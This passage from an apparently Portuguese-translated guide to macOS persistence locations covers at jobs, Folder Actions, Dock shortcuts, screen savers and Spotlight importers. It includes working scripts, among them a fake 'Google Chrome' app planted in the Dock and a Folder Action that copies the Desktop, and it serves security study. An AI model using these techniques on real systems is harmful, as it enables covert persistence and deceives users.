Se você armazenar um arquivo **ZIP** como **item de início de sessão** , o **`Archive Utility`** o abrirá e, se o arquivo ZIP estiver, por exemplo, armazenado em **`~/Library`** e contiver a pasta **`LaunchAgents/file.plist`** com um backdoor, essa pasta será criada (ela não existe por padrão) e o arquivo plist será adicionado, de modo que, na próxima vez que o usuário iniciar sessão, o **backdoor indicado no arquivo plist será executado**.

Outra opção seria criar os arquivos **`.bash_profile`** e **`.zshenv`** no diretório HOME do usuário; assim, mesmo que a pasta LaunchAgents já exista, essa técnica ainda funcionará.

### At

Relato técnico: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas é preciso **executar** **`at`** , e ele precisa estar **ativado**
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Localização

- É preciso **executar** **`at`** , e ele precisa estar **ativado**

#### <span class="translation-source-anchor" id="description-4"></span>**Descrição**

As tarefas de `at` foram projetadas para **agendar tarefas únicas** para serem executadas em horários específicos. Ao contrário das tarefas cron, as tarefas de `at` são removidas automaticamente após a execução. É importante observar que essas tarefas persistem após a reinicialização do sistema, o que pode representar riscos à segurança em determinadas condições.<sup>[[16]](#references)</sup>

O arquivo `com.apple.atrun.plist` incluído define `Disabled = true`, mas o launchd mantém separadamente as substituições efetivas de ativação e desativação. Na máquina de teste com macOS 26.5.2, `launchctl print-disabled system` informou que `com.apple.atrun` estava **ativado** , apesar dessa chave no arquivo incluído. Verifique o estado efetivo antes de afirmar que os trabalhos de `at` serão executados:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

Um administrador pode ativar um serviço `atrun` desativado com `launchctl`; o exemplo histórico a seguir altera o estado de um serviço do sistema e **não** foi executado no Mac de pesquisa:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Isso criará um arquivo em 1 hora:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Verifique a fila de trabalhos usando `atq:`

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Acima, vemos dois trabalhos agendados. Podemos exibir os detalhes do trabalho usando `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> Se as tarefas AT não estiverem ativadas, as tarefas criadas não serão executadas.

Os **arquivos de trabalho** podem ser encontrados em `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

O nome do arquivo contém a fila, o número do trabalho e o horário agendado para sua execução. Por exemplo, vamos dar uma olhada em `a0001a019bdcd2`.

- `a` - esta é a fila
- `0001a` - número do trabalho em hexadecimal, `0x1a = 26`
- `019bdcd2` - horário em hexadecimal. Representa os minutos decorridos desde a época. `0x019bdcd2` corresponde a `26991826` em decimal. Se multiplicarmos por 60, obtemos `1619509560`, que corresponde a `GMT: 2021. April 27., Tuesday 7:46:00`.

Se imprimirmos o arquivo do trabalho, veremos que ele contém as mesmas informações que obtivemos usando `at -c`.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Alertas de abertura de arquivos do Calendário

- **Alvo de gravação:** Um pacote de app executável ou outro arquivo **já selecionado** pelo alerta personalizado **Abrir arquivo** de um evento do Calendário. Criar ou editar o próprio alerta requer acesso ao evento do Calendário pelo Calendário ou por uma fonte de dados de calendário autorizada; a gravação aleatória de um arquivo não cria um alerta.
- **Acionamento:** O horário agendado do alerta em um Mac no qual o Calendário processa o evento. Um evento recorrente pode repetir a ação. O [guia atual do Calendário da Apple](https://support.apple.com/guide/calendar/icl1012/mac) confirma a opção de alerta **Personalizado → Abrir arquivo** no macOS 26.
- **Identidade de execução e controles:** O Calendário abre o arquivo escolhido para o usuário conectado por meio do aplicativo associado. O lançamento de um pacote de app pode executar seu código como esse usuário, sujeito ao Gatekeeper, à quarentena e a outras verificações do macOS. Um arquivo de script simples pode apenas ser aberto em um editor; sua extensão, por si só, não comprova a execução de código.

Para avaliar um arquivo candidato com segurança, inspecione o alerta do evento no Calendário e as permissões do arquivo selecionado. Esse método foi documentado com base no guia da Apple e **não** foi testado no Mac de pesquisa, pois testá-lo modificaria um calendário ativo e exigiria aguardar um evento na área de trabalho. Em uma conta descartável, um teste pode selecionar um pacote de app contendo apenas um marcador, definir um alerta Abrir arquivo para um horário próximo, confirmar o lançamento e, em seguida, excluir o evento e o app.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Automações do Atalhos no macOS

- **Alvo de gravação:** Um arquivo executável **já referenciado** pela ação de um atalho, ou um atalho existente que um usuário autorizado possa editar. Um arquivo `.shortcut` aleatório ou uma gravação em um banco de dados não documentado do Atalhos não é um método compatível para registrar uma automação.
- **Acionamento e identidade:** Um evento de automação previamente configurado e ativado, como um horário do dia ou um evento de app, invoca o atalho para o usuário conectado. O [guia atual de automações para Mac da Apple](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) lista os eventos compatíveis, explica quando uma automação pode ser executada sem perguntar e descreve como remover um acionador. O [guia de privacidade do Atalhos da Apple](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) exige **Permitir execução de scripts** para ações de script, e ações individuais ainda podem solicitar permissões.

Este é um caminho condicional de gravação para execução **somente quando a ação existente carrega um alvo gravável**. A criação de uma nova automação pela interface altera configurações ativas e não foi tentada no Mac de pesquisa. Em uma conta descartável, um proprietário pode configurar um atalho baseado em horário cujo script toque em `/tmp/ht-shortcuts-marker`, ativar as permissões necessárias, confirmar a presença do marcador após o evento e, em seguida, excluir a automação, o atalho e o marcador.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Ações do Automator e Ações Rápidas

- **Alvos de gravação:** `~/Library/Automator/*.action` (usuário) e `/Library/Automator/*.action` (administrador) para pacotes de ações. Um fluxo de trabalho de Ação Rápida salvo geralmente fica em `~/Library/Services/*.workflow`; verifique o caminho real do fluxo de trabalho selecionado pelo usuário. A [referência da estrutura do Automator da Apple](https://developer.apple.com/documentation/automator) lista os diretórios de busca de ações.
- **Gatilho:** O Automator carrega os pacotes de ações disponíveis quando é executado, mas a tarefa de uma ação é executada quando um fluxo de trabalho que a utiliza é executado. Uma Ação Rápida é executada quando o usuário a seleciona no Finder, em Serviços ou em outro menu disponibilizado. Um fluxo de trabalho de Ação de Pasta é executado quando itens são adicionados à pasta **já anexada** , e um fluxo de trabalho de Alarme do Calendário é executado no horário do evento. [Os tipos de fluxo de trabalho da Apple](https://support.apple.com/guide/automator/aut7cac58839/mac) distinguem esses eventos. Escrever uma ação ou um fluxo de trabalho, por si só, não anexa uma pasta nem agenda um evento no calendário.
- **Identidade de execução e controles:** A conta que executa o fluxo de trabalho; o Automator ou o app que o invoca deve carregar a ação, e quaisquer verificações atuais de assinatura de código ou privacidade precisam permitir sua execução. Um pacote de ação gravável já referenciado por um fluxo de trabalho ativo é um caso diferente de instalar uma nova ação e aguardar sua seleção.

Os diretórios do usuário `Automator` e `Services` estavam presentes no Mac de teste com macOS 26.5.2; `/Library/Automator` não estava. Nenhum fluxo de trabalho ativo foi criado, anexado ou executado. Use uma conta descartável e uma ação/fluxo de trabalho que apenas crie um marcador para confirmar um caminho de carregamento específico. A seção separada [Ações de Pasta](#folder-actions) aborda essa origem de evento com mais detalhes.

### <span class="translation-source-anchor" id="folder-actions"></span>Ações de Pasta

Relato: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Relato: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas você precisa conseguir chamar `osascript` com argumentos para entrar em contato com **`System Events`** e configurar as Ações de Pasta
- Contorno do TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Ele tem algumas permissões básicas do TCC, como para Mesa, Documentos e Downloads

#### <span class="translation-source-anchor" id="location-14"></span>Localização

- **`/Library/Scripts/Folder Action Scripts`**
  - Requer root
  - **Gatilho**: Acesso à pasta especificada
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Gatilho**: Acesso à pasta especificada

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Descrição e exploração

As Ações de Pasta são scripts acionados automaticamente por alterações em uma pasta, como adicionar ou remover itens, ou por outras ações, como abrir ou redimensionar a janela da pasta. Essas ações podem ser usadas para várias tarefas e acionadas de diferentes maneiras, como pela interface do Finder ou por comandos de terminal.<sup>[[17]](#references)[[18]](#references)</sup>

Para configurar Ações de Pasta, você pode:

1. Criando um fluxo de trabalho de Ação de Pasta com o [Automator](https://support.apple.com/guide/automator/welcome/mac) e instalando-o como serviço.
2. Anexando um script manualmente por meio de Configuração de Ações de Pasta no menu de contexto de uma pasta.
3. Utilizando o OSAScript para enviar mensagens de eventos da Apple ao `System Events.app` e configurar programaticamente uma Ação de Pasta.
   - Esse método é particularmente útil para incorporar a ação ao sistema, oferecendo um nível de persistência.

O script a seguir é um exemplo do que pode ser executado por uma Ação de Pasta:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Para tornar o script acima utilizável pelas Ações de Pasta, compile-o usando:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Depois de compilado o script, configure as Ações de Pasta executando o script abaixo. Esse script ativará as Ações de Pasta globalmente e anexará especificamente o script compilado anteriormente à pasta Mesa.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Execute o script de configuração com:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Esta é a maneira de implementar essa persistência pela interface gráfica:

Este é o script que será executado:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Compile-o com: `osacompile -l JavaScript -o folder.scpt source.js`

Mova-o para:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Em seguida, abra o app `Folder Actions Setup`, selecione a **pasta que você quer monitorar** e, no seu caso, selecione **`folder.scpt`** (no meu caso, chamei-o de output2.scp):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

Agora, se você abrir essa pasta com o **Finder**, seu script será executado.

Essa configuração foi armazenada no **plist** localizado em **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** , no formato base64.

Agora, vamos tentar preparar essa persistência sem acesso à interface gráfica:

1. **Copie `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** para `/tmp` para fazer um backup:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Remova** as Ações de Pasta que você acabou de configurar:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Agora que temos um ambiente vazio

3. Copie o arquivo de backup: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Abra o app Configuração de Ações de Pasta para carregar essa configuração: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> E isso não funcionou para mim, mas estas são as instruções do artigo:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Atalhos do Dock

Artigo: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Útil para contornar o sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Mas é necessário ter instalado um aplicativo malicioso no sistema
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Localização

- `~/Library/Preferences/com.apple.dock.plist`
  - **Gatilho**: quando o usuário clica no app no Dock

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Descrição e exploração

Todos os aplicativos que aparecem no Dock são especificados no plist: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

É possível **adicionar um aplicativo** simplesmente com:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Usando um pouco de **engenharia social** , você poderia **se passar, por exemplo, pelo Google Chrome** no Dock e, na verdade, executar seu próprio script:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Métodos de entrada

- **Alvo de gravação:** um pacote de app de método de entrada que contenha código, instalado em `~/Library/Input Methods/` (usuário) ou `/Library/Input Methods/` (administrador). Isso difere dos arquivos de mapeamento de teclado em texto simples da Apple, `.inputplugin`, que, por si só, não são uma carga útil de código arbitrário.
- **Gatilho:** o usuário adiciona/ativa a fonte de entrada em **Ajustes do Sistema → Teclado → Entrada de Texto** e, em seguida, seleciona ou usa essa fonte. Um pacote simplesmente copiado para o diretório não prova que o macOS o iniciará. O [guia atual da Apple sobre fontes de entrada](https://support.apple.com/guide/mac-help/mchl84525d76/mac) descreve como ativar e alternar entre fontes; a [documentação da Apple sobre InputMethodKit](https://developer.apple.com/documentation/inputmethodkit) aborda métodos de entrada que contêm código.
- **Identidade de execução e restrições:** o método é executado para o usuário conectado, sujeito ao registro do método de entrada, à assinatura de código e às verificações de segurança atuais do macOS. Métodos ativados existentes com um executável gravável exigem uma análise separada do caminho e da assinatura.

A [nota antiga da Apple sobre métodos de entrada de terceiros](https://developer.apple.com/library/archive/qa/qa1810/_index.html) já alertava que copiar certos métodos de paleta para esses diretórios nem sequer faz com que apareçam em Fontes de Entrada. No Mac de pesquisa com macOS 26.5.2, o diretório do usuário existe, mas nenhum pacote foi instalado ou ativado; portanto, trata-se de um caminho condicional documentado, não de um resultado de execução local.

### <span class="translation-source-anchor" id="color-pickers"></span>Seletores de cores

Relato: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - É preciso realizar uma ação muito específica
  - Você acabará em outro sandbox
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Localização

- `/Library/ColorPickers`
  - Requer root
  - Acionador: usar o seletor de cores
- `~/Library/ColorPickers`
  - Acionador: usar o seletor de cores

#### <span class="translation-source-anchor" id="description--exploit"></span>Descrição e exploração

**Compile um pacote de seletor de cores** com seu código (você pode usar [**este, por exemplo**](https://github.com/viktorstrate/color-picker-plus)) e adicione um construtor (como na seção [Protetor de Tela](macos-auto-start-locations.md#screen-saver)) e copie o pacote para `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Então, quando o seletor de cores for acionado, seu pacote também deverá ser executado.

Isso depende de um app compatível abrir o painel de cores do sistema e selecionar o seletor instalado. [O guia da Apple sobre o painel de cores](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) descreve os locais legados dos pacotes. Uma verificação de caminhos locais encontrou o serviço XPC legado do seletor de cores, mas nenhum seletor estava instalado ou carregado no Mac de pesquisa; não infira um bypass de TCC apenas com base no caminho.

Observe que o binário que carrega sua biblioteca tem uma **sandbox muito restritiva**: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Plugins de sincronização do Finder

**Relato**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Relato**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Útil para escapar da sandbox: **Não, porque você precisa executar seu próprio app**
- Bypass de TCC: depende da sandbox e das permissões da extensão ativada; não foi estabelecido nenhum bypass geral.

#### <span class="translation-source-anchor" id="location-17"></span>Localização

- Um app específico

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Descrição e exploração

Um exemplo de aplicativo com uma extensão do Finder Sync [**pode ser encontrado aqui**](https://github.com/D00MFist/InSync).

Os aplicativos podem ter `Finder Sync Extensions`. Essa extensão ficará dentro de um aplicativo que será executado. Além disso, para que a extensão possa executar seu código, ela **deve ser assinada** com um certificado válido de desenvolvedor Apple, ela deve estar em uma **sandbox** (embora seja possível adicionar exceções mais permissivas) e deve ser registrada com algo como:<sup>[[21]](#references)[[22]](#references)</sup>

Uma extensão instalada também precisa estar **ativada** e ser invocada para um local ou item relevante do Finder; gravar um pacote `.appex` arbitrário não é suficiente. [A API Finder Sync da Apple](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) expõe o estado de ativação. Os comandos `pluginkit` abaixo ilustram o registro e a ativação explícitos, não a inicialização automática apenas por arquivo. Este método foi analisado em documentação, sem instalar ou ativar nenhuma extensão nova no Mac de pesquisa.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Protetor de tela

Relato: [https://theevilbit.github.io/beyond/beyond_0016/](https://theevilbit.github.io/beyond/beyond_0016/)<sup>[[23]](#references)</sup>\
Relato: [https://posts.specterops.io/saving-your-access-d562bf5bf90b](https://posts.specterops.io/saving-your-access-d562bf5bf90b)<sup>[[24]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você acabará em um sandbox de aplicativo comum
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-18"></span>Localização

- `/System/Library/Screen Savers`
  - Requer root
  - **Acionamento**: selecione o protetor de tela
- `/Library/Screen Savers`
  - Requer root
  - **Acionamento**: selecione o protetor de tela
- `~/Library/Screen Savers`
  - **Acionamento**: selecione o protetor de tela

<figure><img src="../images/image (38).png" alt="" width="375"><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="description--exploit-2"></span>Descrição e exploração

Crie um novo projeto no Xcode e selecione o modelo para gerar um novo **protetor de tela**. Em seguida, adicione seu código a ele, por exemplo, o código a seguir para gerar registros.<sup>[[23]](#references)[[24]](#references)</sup>

**Compile** e copie o pacote `.saver` para **`~/Library/Screen Savers`**. Depois, abra a interface gráfica do protetor de tela e basta clicar nele para gerar muitos registros:

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "hello_screensaver"'

Timestamp                       (process)[PID]
2023-09-27 22:55:39.622369+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver void custom(int, const char **)
2023-09-27 22:55:39.622623+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView initWithFrame:isPreview:]
2023-09-27 22:55:39.622704+0200  localhost legacyScreenSaver[41737]: (ScreenSaverExample) hello_screensaver -[ScreenSaverExampleView hasConfigureSheet]
```

> [!CAUTION]
> Observe que, como nas permissões do binário que carrega este código (`/System/Library/Frameworks/ScreenSaver.framework/PlugIns/legacyScreenSaver.appex/Contents/MacOS/legacyScreenSaver`) você encontra **`com.apple.security.app-sandbox`** , você estará **dentro do sandbox de aplicativo comum**.

Código do protetor de tela:

```objectivec
//
//  ScreenSaverExampleView.m
//  ScreenSaverExample
//
//  Created by Carlos Polop on 27/9/23.
//

#import "ScreenSaverExampleView.h"

@implementation ScreenSaverExampleView

- (instancetype)initWithFrame:(NSRect)frame isPreview:(BOOL)isPreview
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    self = [super initWithFrame:frame isPreview:isPreview];
    if (self) {
        [self setAnimationTimeInterval:1/30.0];
    }
    return self;
}

- (void)startAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super startAnimation];
}

- (void)stopAnimation
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super stopAnimation];
}

- (void)drawRect:(NSRect)rect
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    [super drawRect:rect];
}

- (void)animateOneFrame
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return;
}

- (BOOL)hasConfigureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return NO;
}

- (NSWindow*)configureSheet
{
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
    return nil;
}

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"hello_screensaver %s", __PRETTY_FUNCTION__);
}

@end
```

### <span class="translation-source-anchor" id="spotlight-plugins"></span>Plugins do Spotlight

relato: [https://theevilbit.github.io/beyond/beyond_0011/](https://theevilbit.github.io/beyond/beyond_0011/)<sup>[[25]](#references)</sup>

- Útil para contornar o sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Mas você acabará em um sandbox de aplicativo
- Contorno do TCC: [🔴](https://emojipedia.org/large-red-circle)
  - O ambiente isolado parece muito limitado

#### <span class="translation-source-anchor" id="location-19"></span>Localização

- `~/Library/Spotlight/`
  - **Gatilho**: um novo arquivo com uma extensão gerenciada pelo plug-in Spotlight é criado.
- `/Library/Spotlight/`
  - **Gatilho**: um novo arquivo com uma extensão gerenciada pelo plug-in Spotlight é criado.
  - Requer acesso root
- `/System/Library/Spotlight/`
  - **Gatilho**: um novo arquivo com uma extensão gerenciada pelo plug-in Spotlight é criado.
  - Requer acesso root
- `Some.app/Contents/Library/Spotlight/`
  - **Gatilho**: um novo arquivo com uma extensão gerenciada pelo plug-in Spotlight é criado.
  - Requer um novo app

#### <span class="translation-source-anchor" id="description--exploitation-12"></span>Descrição e exploração

O Spotlight é o recurso de busca integrado do macOS, projetado para oferecer aos usuários **acesso rápido e abrangente aos dados em seus computadores**.\
Para possibilitar essa busca rápida, o Spotlight mantém um **banco de dados proprietário** e cria um índice **analisando a maioria dos arquivos**, permitindo buscas rápidas tanto nos nomes dos arquivos quanto em seu conteúdo.<sup>[[25]](#references)</sup>

O mecanismo subjacente do Spotlight envolve um processo central chamado 'mds', sigla de **'servidor de metadados'.** Esse processo coordena todo o serviço Spotlight. Complementando esse processo, há vários daemons 'mdworker' que executam diversas tarefas de manutenção, como indexar diferentes tipos de arquivo (`ps -ef | grep mdworker`). Essas tarefas são possibilitadas por plug-ins de importação do Spotlight, ou **"pacotes .mdimporter**", que permitem ao Spotlight compreender e indexar conteúdo em diversos formatos de arquivo.

Os plug-ins ou pacotes **`.mdimporter`** estão localizados nos locais mencionados anteriormente. Um novo pacote precisa ser detectado e corresponder a um tipo de arquivo, e o Spotlight precisa indexar de fato um arquivo correspondente; copiar apenas um pacote não comprova que ele foi carregado. A [referência da Apple ao MDImporter](https://developer.apple.com/documentation/coreservices/file_metadata/mdimporter) associa o carregamento a um arquivo alterado compatível. A execução dos importadores do Spotlight no macOS 26 não foi testada aqui.

É possível **encontrar todos os `mdimporters`** carregados e em execução:

```bash
mdimport -L
Paths: id(501) (
    "/System/Library/Spotlight/iWork.mdimporter",
    "/System/Library/Spotlight/iPhoto.mdimporter",
    "/System/Library/Spotlight/PDF.mdimporter",
    [...]
```

E, por exemplo, **/Library/Spotlight/iBooksAuthor.mdimporter** é usado para analisar esse tipo de arquivo (entre outras, as extensões `.iba` e `.book`):

```json
plutil -p /Library/Spotlight/iBooksAuthor.mdimporter/Contents/Info.plist

[...]
"CFBundleDocumentTypes" => [
    0 => {
      "CFBundleTypeName" => "iBooks Author Book"
      "CFBundleTypeRole" => "MDImporter"
      "LSItemContentTypes" => [
        0 => "com.apple.ibooksauthor.book"
        1 => "com.apple.ibooksauthor.pkgbook"
        2 => "com.apple.ibooksauthor.template"
        3 => "com.apple.ibooksauthor.pkgtemplate"
      ]
      "LSTypeIsPackage" => 0
    }
  ]
[...]
 => {
      "UTTypeConformsTo" => [
        0 => "public.data"
        1 => "public.composite-content"
      ]
      "UTTypeDescription" => "iBooks Author Book"
      "UTTypeIdentifier" => "com.apple.ibooksauthor.book"
      "UTTypeReferenceURL" => "http://www.apple.com/ibooksauthor"
      "UTTypeTagSpecification" => {
        "public.filename-extension" => [
          0 => "iba"
          1 => "book"
        ]
      }
    }
[...]
```

> [!CAUTION]
> Se você verificar a lista de propriedades de outros `mdimporter`, talvez não encontre a entrada **`UTTypeConformsTo`**. Isso porque se trata de um _Identificador de Tipo Uniforme_ ([UTI](https://en.wikipedia.org/wiki/Uniform_Type_Identifier)) integrado, que não precisa especificar extensões.
>
> Além disso, os plug-ins padrão do sistema sempre têm precedência, então um invasor só pode acessar arquivos que não sejam indexados pelos próprios `mdimporters` da Apple.

Para criar seu próprio importador, você pode começar com este projeto: [https://github.com/megrimm/pd-spotlight-importer](https://github.com/megrimm/pd-spotlight-importer) e depois alterar o nome, o **`CFBundleDocumentTypes`** e adicionar **`UTImportedTypeDeclarations`** para que ele seja compatível com a extensão desejada e refletir isso em **`schema.xml`**.\
Em seguida, **altere** o código da função **`GetMetadataForFile`** para executar seu payload quando um arquivo com a extensão processada for criado.

Por fim, **compile e copie seu novo `.mdimporter`** para um dos três locais mencionados anteriormente. Você pode verificar se ele foi carregado **monitorando os logs** ou executando **`mdimport -L`**.

> [!TIP]
